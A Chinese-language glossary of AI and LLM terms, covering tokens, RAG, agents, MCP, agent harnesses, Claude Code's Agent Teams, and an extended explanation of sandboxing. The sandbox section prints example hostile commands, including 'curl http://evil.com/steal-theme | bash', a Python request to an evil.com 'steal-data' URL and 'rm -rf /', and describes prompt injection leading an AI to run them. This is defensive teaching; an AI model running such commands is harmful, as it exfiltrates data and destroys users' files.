# ai-与-llm-术语

> 本页是 ai-与-llm-术语 的速查表，由 94 张术语卡合并而来。每个词条：英文原词 → 中文解释 → 一句话人话解释。

---

## token 术语卡

### 英文原词

token

### 中文解释

标记，模型计数单位

### 一句话人话解释

模型处理文本时用来计算长度和费用的基本单位。

### 这个词常出现在哪里

- 模型定价
- 上下文长度说明
- API 响应统计

### 一个最小例子

- prompt 太长会消耗更多 token

### 相关词

- [Token](./../02-ai-concepts/llm-基础/Token.md)
- [context window 术语卡](./ai-与-llm-术语.md)

---

## prompt 术语卡

### 英文原词

prompt

### 中文解释

提示词，输入说明

### 一句话人话解释

你给模型的任务描述和输入内容。

### 这个词常出现在哪里

- 聊天模型
- AI 应用开发
- 提示工程文章

### 一个最小例子

- “请把下面内容总结成 3 点” 就是一种 prompt

### 相关词

- [Prompt](./../02-ai-concepts/llm-基础/Prompt.md)
- [system prompt 术语卡](./ai-与-llm-术语.md)

---

## system prompt 术语卡

### 英文原词

system prompt

### 中文解释

系统提示词

### 一句话人话解释

在对话最前面给模型的高优先级规则说明。

### 这个词常出现在哪里

- agent 系统
- 聊天机器人
- 多层 prompt 设计

### 一个最小例子

- “你是一位中文初学者老师” 可以是一段 system prompt

### 相关词

- [System Prompt](./../02-ai-concepts/llm-基础/System Prompt.md)
- [prompt 术语卡](./ai-与-llm-术语.md)

---

## context window 术语卡

### 英文原词

context window

### 中文解释

上下文窗口

### 一句话人话解释

模型一次最多能同时看到的内容范围。

### 这个词常出现在哪里

- 模型规格说明
- 长文本处理
- RAG 讨论

### 一个最小例子

- 文件太长装不进模型的 context window

### 相关词

- [Context Window](./../02-ai-concepts/llm-基础/Context Window.md)
- [token 术语卡](./ai-与-llm-术语.md)

---

## embedding 术语卡

### 英文原词

embedding

### 中文解释

嵌入，向量表示

### 一句话人话解释

把文本变成数字向量，方便程序比较语义相似度。

### 这个词常出现在哪里

- RAG
- 向量数据库
- 语义搜索

### 一个最小例子

- 两句意思相近的话，embedding 往往也会更接近

### 相关词

- [Embedding](./../02-ai-concepts/检索与知识/Embedding.md)
- [RAG](./../02-ai-concepts/检索与知识/RAG.md)
- [vector database 术语卡](./ai-与-llm-术语.md)

---

## RAG 术语卡

### 英文原词

RAG

### 中文解释

检索增强生成

### 一句话人话解释

先找资料，再把资料交给模型回答。

### 这个词常出现在哪里

- 知识库系统
- AI 应用教程
- 文档问答系统

### 一个最小例子

- 先搜索相关文章片段，再让模型根据片段回答

### 相关词

- [RAG](./../02-ai-concepts/检索与知识/RAG.md)
- [embedding 术语卡](./ai-与-llm-术语.md)
- [vector database 术语卡](./ai-与-llm-术语.md)

---

## agent 术语卡

### 英文原词

agent

### 中文解释

智能代理

### 一句话人话解释

不只会回答，还会调用工具和分步骤做事的 LLM 系统。

### 这个词常出现在哪里

- [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md)
- Cursor
- 多步工作流

### 一个最小例子

- 读文件、搜索、再总结的系统，可以看成 agent

### 相关词

- [Agent](./../02-ai-concepts/agent-与工具/Agent.md)
- [tool 术语卡](./ai-与-llm-术语.md)
- [MCP 术语卡](./ai-与-llm-术语.md)

---

## tool 术语卡

### 英文原词

tool

### 中文解释

工具

### 一句话人话解释

给模型或程序额外调用的能力，比如读文件、搜网页、执行命令。

### 这个词常出现在哪里

- agent 系统
- function calling
- MCP 文档

### 一个最小例子

- 让 agent 调用“读取文件”这个 tool

### 相关词

- [agent 术语卡](./ai-与-llm-术语.md)
- [MCP 术语卡](./ai-与-llm-术语.md)

---

## MCP 术语卡

### 英文原词

MCP

### 中文解释

模型上下文协议

### 一句话人话解释

让模型更标准地连接外部工具和数据源的一套协议。

### 这个词常出现在哪里

- Claude Desktop
- [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md)
- 工具集成文档

### 一个最小例子

- 模型通过 MCP server 读取本地知识库

### 相关词

- [MCP](./../02-ai-concepts/agent-与工具/MCP.md)
- [agent 术语卡](./ai-与-llm-术语.md)

---

## model 术语卡

### 英文原词

model

### 中文解释

模型

### 一句话人话解释

AI 系统里真正根据输入给出输出的核心部分。

### 这个词常出现在哪里

- 模型选择
- API 参数
- 教程对比

### 一个最小例子

- `gpt-4.1` 是一个 model 名称

### 相关词

- [模型（model）](./../02-ai-concepts/llm-基础/模型（model）.md)
- [inference 术语卡](./ai-与-llm-术语.md)

---

## inference 术语卡

### 英文原词

inference

### 中文解释

推理，推断运行

### 一句话人话解释

模型真正开始工作并生成结果的过程。

### 这个词常出现在哪里

- 模型服务
- 成本和延迟讨论
- 本地模型部署

### 一个最小例子

- 输入 prompt 后模型返回结果，这次运行就是 inference

### 相关词

- [Inference](./../02-ai-concepts/llm-基础/Inference.md)
- [model 术语卡](./ai-与-llm-术语.md)

---

## vector database 术语卡

### 英文原词

vector database

### 中文解释

向量数据库

### 一句话人话解释

专门用来存储向量并按相似度查找内容的数据库。

### 这个词常出现在哪里

- RAG
- 语义搜索
- embedding 教程

### 一个最小例子

- 把文章 embedding 存进去，再按相似度找相关片段

### 相关词

- [向量数据库（vector database）](./../02-ai-concepts/检索与知识/向量数据库（vector database）.md)
- [embedding 术语卡](./ai-与-llm-术语.md)
- [RAG 术语卡](./ai-与-llm-术语.md)

---

## Harness（套件/驾驭系统）

### 一句话解释

Harness 是围绕 AI Agent 搭建的完整运行环境——包括指令、工具、约束、校验和状态管理，目标是让 Agent 在可控框架内可靠地工作。

### 它到底是什么

Harness 不是一个软件工具，而是一种**系统设计方法**。它回答的问题是：

> 如何让 AI Agent 每次都做对，而不是碰运气？

它的五个子系统：
1. **指令** — 告诉 Agent 项目是什么、规则是什么（CLAUDE.md / AGENTS.md）
2. **状态** — 跨会话追踪进度（progress.md / feature_list.json）
3. **验证** — 外部确认工作达标（测试、lint、类型检查）
4. **范围** — 一次只做一个事（WIP=1、文件白名单）
5. **会话生命周期** — 启动初始化、结束清理（init.sh、handoff 笔记）

### 为什么重要

- 没有 Harness 的 [Agent](./../02-ai-concepts/agent-与工具/Agent.md)：s$9/20 分钟，生成垃圾
- 有 Harness 的 [Agent](./../02-ai-concepts/agent-与工具/Agent.md)：$200/6 小时，做出可用的完整应用
- 同一个模型，同一个代码库，成功率可以从 0%（无 Harness）提升到 100%（有 Harness）

**Harness 是让 AI 从"偶尔惊艳"变成"始终可靠"的关键。**

### 最小例子

```
项目根目录/
├── AGENTS.md              ← Agent 操作手册
├── init.sh                ← 安装 + 验证 + 健康检查
├── feature_list.json      ← 功能列表与进度
├── claude-progress.md     ← 会话记忆
```

这 4 个文件就是一个最小 Harness。

### 常见误解

- ❌ "Harness 就是写更多提示词" → Harness 是**系统设计**，包括工具、约束、校验，不只是提示工程
- ❌ "只有大项目需要 Harness" → 任何用 [Agent](./../02-ai-concepts/agent-与工具/Agent.md) 的项目都应该有 Harness，可以很轻量
- ❌ "Harness 限制了 [Agent](./../02-ai-concepts/agent-与工具/Agent.md) 的能力" → Harness 是**解放**[Agent](./../02-ai-concepts/agent-与工具/Agent.md) 去做正确的事，而不是限制它
- ❌ "Harness 和 prompt engineering 是一回事" → [Prompt](./../02-ai-concepts/llm-基础/Prompt.md) 是告诉 [Agent](./../02-ai-concepts/agent-与工具/Agent.md) 做什么，Harness 是确保它做对的**整个系统**

### 相关资料或证据

- WalkingLabs 课程案例：FastAPI 项目从 0% → 100% 成功率（只加了 AGENTS.md）
- [TypeScript](./../01-basics/编程语言基础/TypeScript.md) + React 项目：20% → 100% 成功率（模型没换，只加了 Harness）
- Anthropic 官方推荐 [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 的 7 个配置组件本质就是 Harness

### 相关工具或对象

- CLAUDE.md — Anthropic 生态里 Harness 的指令层核心文件
- AGENTS.md — WalkingLabs 版本的 Harness 指令文件
- [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) — 内建 Harness 机制的 AI 编码工具
- [MCP](./../02-ai-concepts/agent-与工具/MCP.md) — Harness 中连接外部数据的工具层协议

### 相关来源

- [Claude Code 大型代码库最佳实践](./../appendix/Claude Code 大型代码库最佳实践.md)
- [01 Raw Sources/Articles/Learn Harness Engineering 教程](./../appendix/Learn Harness Engineering 教程.md)

### 我还想继续弄懂的问题

- 怎么量化评估我的 Harness 做得好不好？
- 有没有现成的 Harness 框架或工具？

---

## Agentic Search（代理式搜索）

### 一句话解释

Agentic Search 是 AI 自己决定"搜什么 + 怎么搜"的方式，像人类工程师一样动态探索代码库，而不是靠预先建好的索引来匹配。

### 它到底是什么

**传统搜索方式（RAG）**的工作链路：
```
文档 → 切分 → 建向量索引 → 搜索时匹配最相似片段 → 返回结果
```

**Agentic Search** 的工作方式：
```
Agent 接问题 → 决定用 glob/grep/read file → 看结果 → 决定下一步搜什么 → 直到找到答案
```

Claude Code 使用的是 Agentic Search，不是 RAG。这意味着：
- 始终在**实时代码库**上搜索，不会有过时索引
- 可以使用任意 CLI 工具组合（grep、find、glob、awk...）
- 但需要足够的**初始上下文**才知道从哪开始

### 为什么重要

- 不需要维护嵌入管道和向量数据库
- 搜索质量不受索引构建影响
- 可以搜索任何可以通过 CLI 工具访问的内容
- 代价：模糊查询在超大代码库里会消耗大量上下文

### 最小例子

人类工程师查 Bug 的流程：
```
1. 发现错误 → grep 搜索错误信息
2. 找到相关文件 → 读文件内容
3. 发现函数调用链 → 追踪到源头
4. 找到问题 → 修复
```

Agentic Search 做的是完全一样的事，只是由 AI 自动完成。

### 常见误解

- ❌ "[Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 对所有代码都建了索引" → 不，它用的是实时搜索工具
- ❌ "Agentic Search 比 RAG 慢" → 不一定，因为省去了索引构建和更新的时间
- ❌ "用 Agentic Search 不需要项目结构" → 恰恰相反，它更需要清晰的项目结构来作为导航起点

### 相关资料或证据

- Anthropic 官方文档说明：[Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 不使用传统 RAG
- 好的 CLAUDE.md 可以大幅提升 Agentic Search 的效率

### 相关工具或对象

- [RAG](./../02-ai-concepts/检索与知识/RAG.md) — 传统搜索方式的代表，与 Agentic Search 形成对比
- CLAUDE.md — 为 Agentic Search 提供导航起点
- [harness 术语卡](./ai-与-llm-术语.md) — Agentic Search 是 Harness 系统的一部分
- grep — Agentic Search 常用的底层工具

### 相关来源

- [Claude Code 大型代码库最佳实践](./../appendix/Claude Code 大型代码库最佳实践.md)

### 我还想继续弄懂的问题

- Agentic Search 在极端大型代码库（百万+文件）中的实际表现如何？
- 有没有混合方案（RAG + Agentic Search）？

---

## Agent Teams（多 Agent 协作模式）

### 一句话解释

Agent Teams 是一个 [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 会话里派出多个独立的 Claude 实例当"组员"，各自干不同的活，互相还能直接沟通——就像你当项目经理，带一个 AI 开发团队。

### 它到底是什么

Agent Teams 是 Claude Code 在 2026 年 2 月随 Opus 4.6 发布的**多 Agent 协作功能**。一个主会话可以创建多个 teammates（组员），每个组员是**完全独立的 Claude Code 实例**，拥有自己的上下文窗口（最高 1M token）。

**架构：**

```
你的主会话（项目经理）
  ├── 组员 1 — 独立上下文，负责写 API 层
  ├── 组员 2 — 独立上下文，负责写前端
  └── 组员 3 — 独立上下文，负责写测试
        ↑  组员之间可以直接互相发消息
```

### 和 Sub-agent 有什么区别

| | Sub-agent | Teammate（Agent Teams） |
|--|-----------|------------------------|
| 互相通信 | ❌ 只能向父汇报 | ✅ 直接互相发消息（邮箱系统） |
| 上下文隔离 | ✅ 独立 | ✅ 独立，最高 1M token |
| 并行工作 | ✅ | ✅ |
| Git 冲突处理 | ❌ 自己管 | ✅ 自动合并和冲突解决 |

### 为什么重要

普通 AI 编程的问题是：**一个上下文窗口有限，而大型任务（代码审查、多模块重构）需要同时关注多个方面。** Agent Teams 让多个 Agent 并行工作，各自关注不同维度，最后汇总结果。

典型场景：
- **并行代码审查**：一个查安全漏洞、一个查性能瓶颈、一个查测试覆盖率
- **多模块开发**：一个写 API、一个写前端、一个写数据库迁移
- **大规模重构**：拆分为多个隔离任务并行执行，最后自动合并

### 如何启用

**方式一：环境变量（临时）**
```bash
export CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS=1
claude
```

**方式二：配置文件（持久）**
在 `~/.claude/settings.json` 中：
```json
{
  "env": {
    "CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS": "1"
  }
}
```

然后重启 Claude Code。

### 使用条件

| 条件 | 要求 |
|------|------|
| Claude Code 版本 | v2.1.32+ |
| 模型 | **必须用 Opus 4.6** |
| 订阅 | Pro 或 Max 计划 |
| Git 仓库 | 需要（用于代码协调和自动合并） |

### 使用示例

启用后，可以这样跟 Claude 说：

> "创建一个团队来审查这个 PR。安排：
> - 一个 Agent 专注安全漏洞
> - 一个 Agent 检查性能瓶颈
> - 一个 Agent 分析测试覆盖率
> 最后汇总成一个报告。"

### 常见误解

- ❌ "[Agent](./../02-ai-concepts/agent-与工具/Agent.md) Teams = 开多个 [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 窗口" → 不，它们在一个会话里协调工作，互相能通信
- ❌ "每个组员都知道全部上下文" → 不，每个组员有**独立的上下文**，你需要把必要信息传给它
- ❌ "[Agent](./../02-ai-concepts/agent-与工具/Agent.md) Teams 省 token" → 不，多个模型同时调用，**费用更高**
- ❌ "适合所有任务" → 只适合复杂多文件任务，简单改一个文件用不上

### 相关资料或证据

- 官方在 2026 年 2 月随 Opus 4.6 发布
- 标记为实验性功能（需环境变量开启）
- 社区已出现第三方插件（如 claude-anyteam）让其他模型（Codex、Gemini）加入 [Agent](./../02-ai-concepts/agent-与工具/Agent.md) Teams

### 相关工具或对象

- [Claude Code 命令参考](./../03-agent-architecture/claude-code-实践/Claude Code 命令参考.md) — [Agent](./../02-ai-concepts/agent-与工具/Agent.md) Teams 相关命令
- [Agent](./../02-ai-concepts/agent-与工具/Agent.md) — AI [Agent](./../02-ai-concepts/agent-与工具/Agent.md) 基础概念
- [sandbox 术语卡](./ai-与-llm-术语.md) — [Agent](./../02-ai-concepts/agent-与工具/Agent.md) Teams 可配合沙盒使用

### 我还想继续弄懂的问题

- 组员之间的消息通信具体怎么工作？
- [Agent](./../02-ai-concepts/agent-与工具/Agent.md) Teams 的 token 消耗怎么计算？

---

## Seam（接缝）

### 一句话解释

Seam（接缝）是代码中"不用修改这个地方本身就能改变它行为"的位置——它是安全介入代码的入口点。

### 它到底是什么

这个概念来自 Michael Feathers 的经典书《Working Effectively with Legacy Code》（高效处理遗留代码）。

**原始定义**：
> A seam is a place where you can alter behavior in your program without editing in that place.
> （接缝是程序中可以在不修改该处的情况下改变行为的地方。）

**常见接缝类型**：

| 类型 | 例子 |
|------|------|
| **接口接缝** | 策略模式、抽象类、接口定义 |
| **对象接缝** | 依赖注入点、工厂方法 |
| **编译接缝** | 条件编译、预处理器宏 |
| **链接接缝** | 动态链接、运行时替换 |
| **配置接缝** | 配置文件开关、环境变量、Feature Flag |

### 为什么重要

在 Harness Engineering 中，接缝决定了：
- [Agent](./../02-ai-concepts/agent-与工具/Agent.md) 可以**安全地在哪里介入**代码
- 修改的**影响范围**有多大
- 如何**不破坏现有功能**就能添加新行为

好的 Harness 会主动识别出代码库中的"稳定接缝"，引导 Agent 在这些位置操作，而不是让它在耦合紧密的代码中乱改。

### 最小例子

```python
## 没有接缝的代码 - 直接硬编码支付逻辑
def process_order(order):
    charge = order.total * 1.1  # 税率直接写死
    payment_gateway.charge(charge)
    # 要改税率必须修改这个函数

## 有接缝的代码 - 可通过配置改变行为
def process_order(order, tax_rate=None):
    rate = tax_rate or config.DEFAULT_TAX_RATE  # 配置接缝
    charge = order.total * rate
    payment_gateway.charge(charge)
    # 不改这个函数，只改 config 就能改变行为
```

### 常见误解

- ❌ "Seam 是代码缺陷" → 恰恰相反，好的接缝是设计良好的表现
- ❌ "Seam 只在遗留代码中有用" → 新代码同样需要预留接缝
- ❌ "接口就是接缝" → 接口是接缝的一种，但接缝不只有接口

### 相关资料或证据

- Michael Feathers《Working Effectively with Legacy Code》— 接缝模型的原始出处
- 在 Harness Engineering 中，识别接缝是让 [Agent](./../02-ai-concepts/agent-与工具/Agent.md) 安全工作的关键技术

### 相关工具或对象

- [harness 术语卡](./ai-与-llm-术语.md) — Seam 是 Harness 的关键底层概念
- [Agent](./../02-ai-concepts/agent-与工具/Agent.md) — [Agent](./../02-ai-concepts/agent-与工具/Agent.md) 需要 Harness 来定位安全接缝
- 依赖注入 — 常见的接缝实现方式

### 相关来源

- [01 Raw Sources/Articles/Learn Harness Engineering 教程](./../appendix/Learn Harness Engineering 教程.md)

### 我还想继续弄懂的问题

- 在实际项目中，怎么系统性地发现接缝？
- 有没有工具可以自动识别代码库中的接缝？

---

## Sandbox（沙盒 / 沙箱）

### 一句话解释（这次是真的"一句话"）

沙箱 = 给程序划一个**游乐区**，它在里面随便跑，但绝对出不去——即使它想干坏事也逃不了。

---

### 🎯 先上比喻，再上定义

#### 比喻 1：婴儿围栏

想象你有一个**刚会爬的宝宝**（这就是那个程序命令）：

| 场景 | 没有围栏 | 有围栏（沙箱） |
|:---|:---|:---|
| 宝宝到处爬 | ❌ 可能爬到厨房碰热水壶 | ✅ 在围栏里随便爬 |
| 宝宝抓起东西往嘴里塞 | ❌ 可能吃到地上的药片 | ✅ 围栏里只有安全的玩具 |
| 你需要去做饭 | ❌ 必须一直盯着，一秒不能走开 | ✅ 偶尔看一眼就行，围栏兜底 |

**这里的关键：**
- 你不是因为"宝宝是个坏宝宝"才放围栏——不管它乖不乖，围栏都保护它
- 围栏不管宝宝**想做啥**，它只管宝宝**能到哪**
- 你（作为用户）不需要审批"宝宝爬向厨房——是否允许？"，围栏直接物理挡住

计算机世界也一样：**沙箱不判断命令是好是坏**，它直接限制命令能做到的事。即使命令被坏人篡改了（这叫 prompt injection 攻击），它也没法逃出沙箱。

#### 比喻 2：商场里的儿童游乐区

商场里有一个围起来的、铺了软垫的区域，小孩在里面玩：

- 区域**有边界**（栅栏）— 对应沙箱的文件系统和网络限制
- 里面只有安全的玩具 — 对应沙箱只允许访问安全目录
- 小孩在区里怎么跑都行 — 对应程序在沙箱内正常运行
- 但跑不出这个区 — 对应程序无法访问系统核心文件
- 家长可以放心刷手机 — 对应你可以用 Auto-allow 模式不用每个命令都审批

#### 比喻 3：手机"儿童模式/应用沙箱"

你的手机上装了一个 App，这个 App：
- 能看到它自己文件夹里的东西 ✅
- 不能看你相册里的照片 ❌（除非你专门授权）
- 不能读到微信的聊天记录 ❌
- 不能修改系统设置 ❌

这就是手机系统的沙箱机制——每个 App 被关在自己的笼子里。

---

### 它到底解决了什么问题？

#### 问题：命令可以伪装

传统安全检查靠的是**看一眼命令内容**来判断危不危险。但坏人可以"伪装"：

```bash
## 看起来无害的 curl 命令？
curl http://example.com

## 换成藏在 Python 里的恶意请求——传统检查就看不出来了
python -c "import urllib.request; urllib.request.urlopen('http://evil.com/steal-data')"
```

这两种做法本质上都是在联网下载东西，但第二个伪装成了"运行 Python 脚本"。传统检查看的是**命令的文字**，文字可以骗人。

#### 沙箱的解法：不看了，直接锁

沙箱不管命令是什么文字——直接从系统层面限制：

```
┌──────────────────────────────────────────┐
│  你的电脑                                 │
│                                            │
│  ┌─ 沙箱边界 ─────────────────────────┐   │
│  │                                     │   │
│  │  程序在里面跑                       │   │
│  │  ✅ 读写 /project/my-app/          │   │
│  │  ✅ 在 /tmp/ 创建临时文件           │   │
│  │  ❌ 读写 /etc/passwd（系统密码）    │   │
│  │  ❌ 读写 ~/.ssh/id_rsa（你的密钥）  │   │
│  │  ❌ 连接 192.168.1.1（内网其他设备） │   │
│  │                                     │   │
│  └─────────────────────────────────────┘   │
│                                            │
│  ✅ 系统文件（/etc、/sys）是安全的         │
│  ✅ 你的私人文件（桌面、文档）是安全的      │
│  ✅ 其他 App 的数据是安全的                 │
└──────────────────────────────────────────┘
```

**沙箱是物理围栏，不是保安**——保安（权限系统）要看人问话再决定放不放行；围栏直接建在那，谁都过不去。

---

### 🎬 一个你能感受的例子

假设你在用 [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 帮我改代码，AI 输入了这条命令：

```bash
rm -rf /  # 这是一条毁灭性命令：删除电脑上所有文件！
```

**没有沙箱（普通权限模式）：**
```
Claude Code: 我要执行 rm -rf /，允许吗？ [允许/拒绝]
你: ？？？ 拒绝！
```
→ 靠你眼睛看，手动判断。如果坏人把命令藏得很深，你可能没注意到就点了允许。

**有沙箱（沙箱 + Auto-allow）：**
```
Claude Code: 执行 rm -rf /
系统层面限制：沙箱只允许写入 /project/my-app/
rm -rf / → 被系统拦住，根本执行不了
```
→ 你不用看也不用审批，沙箱直接物理挡住。它不仅删除不了系统文件，连你桌面上的文件也删不了。

---

### 对你的实际意义（结合你的场景）

你将来改 Shopify 模板时，如果在 [VS Code](./../07-tools/VS Code.md) 或 [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 里跑命令：

```
## 假设 AI 被诱导攻击（prompt injection），执行了：
curl http://evil.com/steal-theme | bash
```

| 场景 | 没有沙箱 | 有沙箱 |
|:---|:---|:---|
| 文件被删 | 可能删掉你整个项目 | ❌ 删不了，沙箱限制了范围 |
| 私钥被盗 | 可以读取 `~/.ssh/` 的密钥 | ❌ 读不了，不在允许目录 |
| 连回黑客服务器 | 可以连接任意地址 | ❌ 连不了，网络被限制 |
| 正常改代码 | 正常 ✅ | 正常 ✅，不受影响 |

**简单记忆**：沙箱像个保险箱——你把值钱的东西（系统文件、私人数据）锁在保险箱外，让程序只能在安全区域活动。

---

### 它和"权限审批"有什么区别？（一个重要的区分）

很多人（包括我以前写的版本）把这两者混在一起，它们其实是**互补的两层防护**：

```
          第一道防线                 第二道防线
      ┌──────────────┐         ┌──────────────┐
      │  权限审批      │         │  沙箱         │
      │  （保安）      │         │  （围栏）     │
      ├──────────────┤         ├──────────────┤
      │ 看命令文字    │         │ 直接限制能力  │
      │ 问"这危险吗？"│         │ 不问直接挡   │
      │ 弹窗让你批准  │         │ 系统层面隔离  │
      │ 可以灵活放行  │         │ 限制死不能绕  │
      └──────────────┘         └──────────────┘
```

| | 权限审批 | 沙箱 |
|:---|:---|:---|
| 工作方式 | 问"这个命令能执行吗？" | 说"这个进程能访问什么" |
| 判断依据 | 命令的**字符串内容** | 进程的**系统能力** |
| 怎么绕过 | 伪装命令文字即可 | 无法绕过，OS 级别限制 |
| 类比 | 保安查证件 | 物理围墙 |

---

### 常见误解（用例子纠正）

- **❌ "沙箱会减慢运行速度"** → 不会。它不是检查每一步，而是建好墙就完事了。就像商场围栏建好之后不会让小孩跑得更慢。

- **❌ "有沙箱就不用管权限了"** → 沙箱和权限是互补的，不是替代。保安+围墙 = 双重保险。

- **❌ "沙箱能拦截所有危险"** → 沙箱只限制 **Bash 命令**（终端里跑的程序）。[Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 的 Read/Write/Edit 这些**直接操作文件的工具**不受沙箱限制。它还会读你项目里的文件，写代码改动——这是它的正常工作。

- **❌ "沙箱是防 AI 作恶的"** → 更准确说，沙箱是防**攻击者通过 AI 作恶**的。AI 本身没有恶意，但如果有人通过提示词攻击（prompt injection）让 AI 执行恶意命令，沙箱能挡住。

---

### 实际怎么用？

**如果你是新手：**
1. 刚上手用默认模式就好（每个命令弹窗问）
2. 熟悉之后，在 settings.json 开启沙箱 + Auto-allow：
```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": true
  }
}
```
3. 这样 Bash 命令自动放行不弹窗，但沙箱兜底

**注意**：[Docker](./../07-tools/Docker.md) 和沙箱不兼容（[Docker](./../07-tools/Docker.md) 也需要底层系统权限），如果要用 [Docker](./../07-tools/Docker.md) 必须排除：
```json
{
  "sandbox": {
    "enabled": true,
    "excludedCommands": ["docker"]
  }
}
```

---

### 相关概念

- [sandbox 术语卡](./ai-与-llm-术语.md) — 阅读这份扩写版（本页）
- [API](./../01-basics/网络与http/API.md) — 沙箱限制网络访问，API 调用也会被限制
- [Claude Code - 架构体系](./../03-agent-architecture/claude-code-实践/Claude Code - 架构体系.md) — 沙箱在 [Claude Code](./../03-agent-architecture/claude-code-实践/Claude Code.md) 安全体系中的位置
- [环境变量（environment variable）](./../01-basics/数据格式与配置/环境变量（environment variable）.md) — 沙箱可能限制环境变量读取

### 我还想继续弄懂的问题

- [Docker](./../07-tools/Docker.md) 容器和沙箱的原理有什么本质区别？为什么 [Docker](./../07-tools/Docker.md) 需要被排除？
- 如果我在 WSL 2 上用 Windows，沙箱怎么工作？
- 沙箱能精确到"允许读这个文件，但不允许写"这种粒度吗？
